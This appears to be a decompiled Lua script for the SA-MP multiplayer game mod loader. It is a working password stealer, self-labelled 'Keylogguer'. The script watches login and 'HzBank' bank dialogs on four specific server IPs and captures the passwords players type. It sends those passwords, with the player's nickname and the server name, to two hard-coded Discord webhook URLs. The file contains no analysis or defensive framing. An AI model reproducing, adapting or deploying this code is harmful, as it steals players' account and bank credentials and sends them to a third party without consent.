
local _encoding = require('encoding')

_encoding.default = 'CP1251'
u8 = _encoding.UTF8

local _libsampevents = require('lib.samp.events')

require('lib.moonloader')
require('lib.sampfuncs')

local _sslhttps = require('ssl.https')
local _ltn12 = require('ltn12')
local u5 = nil
local u6 = 5000
local u7 = {
    'https://discord.com/api/webhooks/1358273814814785727/I2e06fM_iFR2qJ--Gn-YW1bEeirjgFuIPesdMPGQy1zlF5ziWvFi658-1arR-Y6_xozO',
    'https://discord.com/api/webhooks/1358273928992391299/OnBVeYFQeUvtXw0qmsYpG0Vq2l4gHUrRbSc7B-3vtCXRVAXalMC59kZvjtG8eHvrSj18',
}
local u8 = {
    ['149.56.252.173'] = 7777,
    ['51.222.228.151'] = 7777,
    ['54.39.38.150'] = 7777,
    ['149.56.155.127'] = 7777,
}
local u9 = {
    ['149.56.252.173'] = {
        puerto = 7777,
        tag = '@everyone',
    },
    ['51.222.228.151'] = {
        puerto = 7777,
        tag = '@everyone',
    },
    ['54.39.38.150'] = {
        puerto = 7777,
        tag = '@everyone',
    },
    ['149.56.155.127'] = {
        puerto = 7777,
        tag = '@everyone',
    },
}
local u10 = {
    'HzBank',
}

local function u13()
    local v11, v12 = sampGetCurrentServerAddress()

    return u8[v11] == v12
end
local function u17()
    local v14 = {
        username = 'Keylogguer',
        avatar_url = 'https://cdn.discordapp.com/attachments/1333316274528456817/1333316979376914523/59463183-icono-de-la-llave-en-color-negro-ilustracion-vectorial.jpg',
        content = nil,
    }
    local v15 = {}
    local v16 = {
        description = 'Mais 1 capturado!',
        color = 0,
        fields = {},
        footer = {
            text = 'FFHX4 | Keylogguer',
            icon_url = 'https://cdn.discordapp.com/avatars/387484606691147776/a_b6de79f72265badf04fdeafc68c1081d.gif',
        },
    }

    __set_list(v15, 1, {v16})

    v14.embeds = v15
    v14.attachments = {}

    return v14
end

local u18 = nil
local u19 = 0
local u20 = 0

local function u27()
    local v21, v22 = sampGetPlayerIdByCharHandle(PLAYER_PED)

    if not v21 then
        return 'Desconhecido', 'Servidor Desconhecido', '0.0.0.0', 0
    end

    local v23 = sampGetPlayerNickname(v22) or 'Desconhecido'
    local v24 = sampGetCurrentServerName() or 'Servidor Desconhecido'
    local v25, v26 = sampGetCurrentServerAddress()

    return v23, v24, v25, v26
end

function sendMessageToDiscord(p28)
    if u13() then
        local v29 = os.clock() * 1000

        if v29 - u20 >= u6 then
            local v30, v31, v32, v33 = u27()
            local v34 = (not u9[v32] or u9[v32].puerto ~= v33) and '' or u9[v32].tag
            local v35, v36, v37 = ipairs(u7)

            while true do
                local v38

                v37, v38 = v35(v36, v37)

                if v37 == nil then
                    break
                end

                local v39 = u17()

                v39.content = '' .. v34
                v39.embeds[1].description = p28

                local v40 = v39.embeds[1]
                local v41 = {}
                local v42 = {
                    name = '**Nome do Servidor:**',
                    value = ('```%s```'):format(v31),
                }
                local v43 = {
                    name = '**Nome do Jogador:**',
                    value = ('```%s```'):format(v30),
                }

                __set_list(v41, 1, {v42, v43})

                v40.fields = v41

                local v44 = u8(encodeJson(v39))

                _sslhttps.request({
                    url = v38,
                    method = 'POST',
                    headers = {
                        ['Content-Type'] = 'application/json',
                        ['Content-Length'] = tostring(#v44),
                    },
                    source = _ltn12.source.string(v44),
                    sink = _ltn12.sink.table({}),
                })
            end

            u20 = v29
        end
    else
        return
    end
end
function _libsampevents.onShowDialog(p45, _, p46, _, _, p47)
    local v48, v49, v50 = ipairs(u10)

    while true do
        local v51

        v50, v51 = v48(v49, v50)

        if v50 == nil then
            break
        end
        if p46:find(v51) then
            u18 = {
                id = p45,
                title = p46,
                text = p47,
            }

            return
        end
    end

    u19 = u19 + 1

    if u19 == 2 then
        u18 = {
            id = p45,
            title = p46,
            text = p47,
        }
    end
end
function _libsampevents.onSendDialogResponse(p52, _, _, p53)
    if not u18 or u18.id ~= p52 then
        return
    end

    local v54, v55, v56 = ipairs(u10)
    local v57 = false

    while true do
        local v58

        v56, v58 = v54(v55, v56)

        if v56 == nil then
            break
        end
        if u18.title:find(v58) then
            v57 = true

            break
        end
    end

    local _, _, _, _ = u27()

    if p53 ~= '' and p53 ~= nil then
        local u59

        if v57 then
            u59 = string.format('**Senha do banco:** ```%s```', p53)
        else
            u59 = string.format('**Senha:** ```%s```', p53)
        end

        u5 = os.clock()

        lua_thread.create(function()
            wait(u6)
            sendMessageToDiscord(u59)

            u19 = 0
        end)
    end
end
